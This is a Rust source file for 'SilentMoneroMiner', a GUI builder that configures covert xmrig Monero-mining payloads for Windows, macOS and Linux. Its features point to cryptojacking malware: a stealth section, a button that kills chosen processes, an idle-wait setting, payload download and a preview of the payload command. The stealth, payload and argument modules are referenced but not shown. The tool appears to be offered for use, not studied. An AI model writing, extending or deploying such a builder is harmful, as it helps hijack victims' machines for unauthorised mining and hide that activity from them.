//! SilentMoneroMiner - Monero (XMR) miner payload manager.
//!
//! A Rust rewrite of the original (VB.NET/C#) "Silent XLA Miner Builder"
//! with a dark-themed egui GUI. It configures an xmrig (Monero / RandomX)
//! payload and can download prebuilt xmrig binaries for Windows, macOS and
//! Linux.

mod args;
mod config;
mod payload;
mod stealth;

use crate::config::{Config, TargetOs};

struct SilentMoneroMinerApp {
    config: Config,
    status: Option<String>,
}

impl SilentMoneroMinerApp {
    fn new() -> Self {
        Self {
            config: Config::default(),
            status: None,
        }
    }

    fn ui(&mut self, ui: &mut egui::Ui) {
        ui.heading("SilentMoneroMiner");
        ui.label("Monero (XMR) miner payload manager");
        ui.separator();

        // Payload target OS selection.
        {
            let mut target = self.config.target_os;
            egui::ComboBox::from_label("Payload target OS")
                .selected_text(target.as_str())
                .show_ui(ui, |ui| {
                    ui.selectable_value(&mut target, TargetOs::Windows, "Windows");
                    ui.selectable_value(&mut target, TargetOs::MacOs, "macOS");
                    ui.selectable_value(&mut target, TargetOs::Linux, "Linux");
                });
            self.config.target_os = target;
        }

        // Mining settings.
        ui.heading("Mining");
        ui.text_edit_singleline(&mut self.config.pool_url);
        ui.text_edit_singleline(&mut self.config.username);
        ui.text_edit_singleline(&mut self.config.password);
        ui.text_edit_singleline(&mut self.config.wallet);
        // Donation percent.
        let mut pct = self.config.donate_percent;
        ui.add(egui::Slider::new(&mut pct, 0.0..=10.0));
        ui.label(format!("Donation percent: {}%", pct));
        self.config.donate_percent = pct;
        ui.text_edit_singleline(&mut self.config.advanced_params);
        ui.text_edit_singleline(&mut self.config.cpu_max_threads_hint);

        // Stealth (Windows-only features).
        ui.heading("Stealth");
        ui.add(egui::Checkbox::new(&mut self.config.stealth_enabled, "Enable stealth"));
        let mut stealth_targets_str = self.config.stealth_targets.join(", ");
        ui.text_edit_singleline(&mut stealth_targets_str);
        self.config.stealth_targets = Config::parse_csv(&stealth_targets_str);
        let mut kill_targets_str = self.config.kill_targets.join(", ");
        ui.text_edit_singleline(&mut kill_targets_str);
        self.config.kill_targets = Config::parse_csv(&kill_targets_str);
        ui.text_edit_singleline(&mut self.config.idle_wait_minutes);
        ui.add(egui::Checkbox::new(&mut self.config.nicehash, "NiceHash"));
        ui.add(egui::Checkbox::new(&mut self.config.no_cpu, "No CPU"));
        ui.add(egui::Checkbox::new(&mut self.config.tls, "TLS"));

        // Payload section.
        ui.heading("Payload");
        ui.text_edit_singleline(&mut self.config.payload_dir);
        if ui.button("Download payload").clicked() {
            let config = self.config.clone();
            match payload::download_payload(&config) {
                Ok(path) => {
                    self.status = Some(format!("Payload: {}", path.display()));
                }
                Err(e) => {
                    self.status = Some(format!("Error: {e}"));
                }
            }
        }
        if ui.button("Kill kill-targets").clicked() {
            match stealth::kill_processes(&self.config.kill_targets) {
                Ok(killed) => self.status = Some(format!("Killed: {}", killed.join(", "))),
                Err(e) => self.status = Some(format!("Error: {e}")),
            }
        }

        // Command preview.
        ui.heading("Payload command");
        let command = args::build_command(&self.config);
        ui.monospace(command.as_str());

        if let Some(status) = &self.status {
            ui.label(status);
        }
    }
}

impl eframe::App for SilentMoneroMinerApp {
    fn ui(&mut self, ui: &mut egui::Ui, _frame: &mut eframe::Frame) {
        self.ui(ui);
    }
}

fn main() -> eframe::Result {
    let options = eframe::NativeOptions::default();
    eframe::run_native(
        "SilentMoneroMiner",
        options,
        Box::new(|cc: &eframe::CreationContext<'_>| {
            // Force a dark theme.
            cc.egui_ctx.set_visuals(egui::Visuals::dark());
            Ok(Box::new(SilentMoneroMinerApp::new()))
        }),
    )
}
